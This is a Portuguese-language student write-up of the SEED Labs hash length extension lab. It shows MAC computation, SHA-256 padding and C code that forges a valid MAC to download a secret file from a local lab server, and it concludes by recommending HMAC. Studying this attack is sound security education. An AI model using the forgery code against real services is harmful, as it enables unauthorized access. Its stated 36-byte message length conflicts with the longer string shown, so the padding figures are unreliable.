# Trabalho realizado na semana #10

# SEED Labs - Hash Length Extension Attack Lab

### Introdução
O objetivo deste trabalho foi explorar e compreender a vulnerabilidade da extensão de comprimento em funções de hash utilizadas para autenticação. Este ataque permite criar autenticações (MACs) válidas para mensagens manipuladas sem conhecimento da chave secreta, evidenciando a necessidade de métodos robustos como o HMAC.

### Ambiente de Trabalho

1. **Configuração do Ambiente**:
   - **Preparação**:
     Baixamos e descompactamos o arquivo de setup do laboratório:
     ```bash
     curl https://seedsecuritylabs.org/Labs_20.04/Files/Crypto_Hash_Length_Ext/Labsetup.zip -o Labsetup.zip
     unzip Labsetup.zip
     cd Labsetup
     ```
   - **Construção e Inicialização**:
     Configuramos os containers com:
     ```bash
     sudo docker-compose build
     sudo docker-compose up
     ```
   - Verificamos os containers ativos com:
     ```bash
     sudo docker ps
     ```
     Container ativo identificado: `www-10.9.0.80`.

2. **Configuração do Sistema**:
   - Adicionamos o domínio ao arquivo `/etc/hosts`:
     ```
     10.9.0.80 www.seedlab-hashlen.com
     ```
     Isso garantiu o mapeamento correto para acesso ao servidor.

3. **Acesso ao Container**:
   - Abrimos uma shell no container para explorar o ambiente:
     ```bash
     sudo docker exec -it www-10.9.0.80 /bin/bash
     ```

### Tarefa 1: _Send Request to List Files_

1. **Construção do Pedido**:
   - A mensagem base para o pedido foi:
     ```
     123456:myname=BeatrizPereira&uid=1001&lstcmd=1
     ```
   - Calculamos o MAC:
     ```bash
     echo -n "123456:myname=BeatrizPereira&uid=1001&lstcmd=1" | sha256sum
     ```
     Resultado:
     ```
     0c94154f8d87562470becaae23ddb271414a68c9ad909c1c9ea211812d9e4ed0
     ```
     ![1](assets/LOGBOOK10/s1.png)


2. **Envio do Pedido**:
   - URL construída:
     ```
     http://127.0.0.1/?myname=BeatrizPereira&uid=1001&lstcmd=1&mac=0c94154f8d87562470becaae23ddb271414a68c9ad909c1c9ea211812d9e4ed0
     ```
   - Enviamos o pedido:
     ```bash
     curl "http://127.0.0.1/?myname=BeatrizPereira&uid=1001&lstcmd=1&mac=0c94154f8d87562470becaae23ddb271414a68c9ad909c1c9ea211812d9e4ed0"
     ```
   - Resposta do servidor:
     ```
     Yes, your MAC is valid
     List Directory:
     - key.txt
     - secret.txt
     ```
     ![2](assets/LOGBOOK10/s2.png)

3. **Realizar o Comando de Download**:
   - Mensagem para baixar o ficheiro `secret.txt`:
     ```
     123456:myname=BeatrizPereira&uid=1001&lstcmd=0&download=secret.txt
     ```
   - Calculamos o MAC:
     ```bash
     echo -n "123456:myname=BeatrizPereira&uid=1001&lstcmd=0&download=secret.txt" | sha256sum
     ```
     Resultado:
     ```
     092128deec819b6f0ec92bbd93512d721f1f5d2cce1e87bdddf2b9f877da74a6
     ```

   - URL construída:
     ```
     http://127.0.0.1/?myname=BeatrizPereira&uid=1001&lstcmd=0&download=secret.txt&mac=092128deec819b6f0ec92bbd93512d721f1f5d2cce1e87bdddf2b9f877da74a6
     ```
   - Enviamos o pedido:
     ```bash
     curl "http://127.0.0.1/?myname=BeatrizPereira&uid=1001&lstcmd=0&download=secret.txt&mac=092128deec819b6f0ec92bbd93512d721f1f5d2cce1e87bdddf2b9f877da74a6"
     ```
   - Resposta do servidor:
     ```
     Yes, your MAC is valid
     File Content:
     TOP SECRET.
     DO NOT DISCLOSE.
     ```
     ![3](assets/LOGBOOK10/s3.png)

4. **Obtenção do IP do Container**:
   - Utilizamos o seguinte comando para obter o IP do container:
     ```bash
     sudo docker inspect -f '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}' www-10.9.0.80
     ```
   - IP retornado:
     ```
     10.9.0.80
     ```
     ![4](assets/LOGBOOK10/s4.png)

5. **Acesso ao Servidor via Navegador**:
   - Testamos o acesso ao servidor via navegador usando o IP e a URL:
     ```
     http://10.9.0.80/?myname=BeatrizPereira&uid=1001&lstcmd=0&download=secret.txt&mac=092128deec819b6f0ec92bbd93512d721f1f5d2cce1e87bdddf2b9f877da74a6
     ```
   - O ficheiro foi acessado com sucesso.
   ![5](assets/LOGBOOK10/site.png)


---

### Tarefa 2: _Create Padding_

1. **Análise do Comprimento**:
   - Mensagem: `123456:myname=BeatrizPereira&uid=1001&lstcmd=1`.
   - Comprimento: 36 bytes (288 bits).

2. **Cálculo do Padding**:
   - Utilizamos Python para calcular o padding necessário:
     ```python
     payload = bytearray("123456:myname=BeatrizPereira&uid=1001&lstcmd=1", 'utf8')
     length_field = (len(payload) * 8).to_bytes(8, 'big')
     padding = b'\x80' + b'\x00' * (64 - len(payload) - 1 - 8) + length_field
     print(''.join('%{:02x}'.format(x) for x in padding))
     ```
     Resultado (URL-encoded):
     ```
     %80%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%01%20
     ```
   - Este padding ajusta a mensagem para múltiplos de 64 bytes.

### Tarefa 3: _The Length Extension Attack_

1. **Problema Inicial**:
   - Utilizamos o seguinte código no ficheiro `length_ext.c` para calcular o novo MAC:
     ```c
     #include <stdio.h>
     #include <arpa/inet.h>
     #include <openssl/sha.h>

     int main() {
         unsigned char buffer[SHA256_DIGEST_LENGTH];
         SHA256_CTX c;

         SHA256_Init(&c);
         for (int i = 0; i < 64; i++) SHA256_Update(&c, "*", 1);

         c.h[0] = htonl(0x0c94154f);
         c.h[1] = htonl(0x8d875624);
         c.h[2] = htonl(0x70becaae);
         c.h[3] = htonl(0x23ddb271);
         c.h[4] = htonl(0x414a68c9);
         c.h[5] = htonl(0xad909c1c);
         c.h[6] = htonl(0x9ea21181);
         c.h[7] = htonl(0x2d9e4ed0);

         SHA256_Update(&c, "&download=secret.txt", 20);
         SHA256_Final(buffer, &c);

         printf("Novo MAC: ");
         for (int i = 0; i < 32; i++) printf("%02x", buffer[i]);
         printf("\n");

         return 0;
     }
     ```

2. **Resultados**:
   - Novo MAC gerado:
     ```
     6a60e573390831027903bd8c86f2eeb1d22dd2d9e78856854880669e8a31a300
     ```
   - URL construída utilizando o pedido construído na Task 1, o padding calculado na Task 2 e o MAC calculado nesta tarefa:
     ```
     http://10.9.0.80/?myname=BeatrizPereira&uid=1001&lstcmd=1%80%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%01%20&&download=secret.txt&mac=6a60e573390831027903bd8c86f2eeb1d22dd2d9e78856854880669e8a31a300
     ```
   - Resposta do servidor:
     ```
     Yes, your MAC is valid
     File Content:
     TOP SECRET.
     DO NOT DISCLOSE.
     ```
     ![6](assets/LOGBOOK10/task3.png)


---
### Conclusão Geral
- Este laboratório demonstrou a fragilidade de métodos de autenticação que concatenam diretamente a chave e a mensagem para calcular o MAC.
- O ataque de extensão de comprimento permitiu manipular pedidos autenticados sem conhecimento da chave secreta.
- Métodos seguros como HMAC devem ser usados para evitar este tipo de ataque.



